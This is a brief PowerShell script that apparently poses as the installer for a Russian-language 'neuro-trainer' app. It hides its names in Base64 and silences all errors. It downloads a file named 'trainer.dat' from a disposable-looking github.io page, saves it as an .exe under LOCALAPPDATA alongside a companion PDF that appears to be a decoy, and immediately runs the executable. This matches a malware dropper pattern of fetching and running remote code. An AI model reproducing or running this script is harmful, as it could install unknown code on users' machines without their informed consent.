$ErrorActionPreference='SilentlyContinue'
$ProgressPreference='SilentlyContinue'
try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12}catch{}
$b=[Text.Encoding]::UTF8
$n=$b.GetString([Convert]::FromBase64String('0J3QtdC50YDQvi3RgtGA0LXQvdCw0LbRkdGA'))
$p=$b.GetString([Convert]::FromBase64String('0J/QvtGP0YHQvdC40YLQtdC70YzQvdCw0Y8g0LfQsNC/0LjRgdC60LAg0Log0L3QtdC50YDQvi3RgtGA0LXQvdCw0LbRkdGA0YM='))
$d=Join-Path $env:LOCALAPPDATA ('Programs\'+$n)
New-Item -ItemType Directory -Force -Path $d | Out-Null
$exe=Join-Path $d ($n+'.exe')
$pdf=Join-Path $d ($p+'.pdf')
$u='https://sosksksjxjsjsjsus-creator.github.io/neuro-trainer/assets/'
Invoke-WebRequest -UseBasicParsing -Uri ($u+'trainer.dat') -OutFile $exe
Invoke-WebRequest -UseBasicParsing -Uri ($u+'guide.pdf') -OutFile $pdf
Start-Process -FilePath $exe
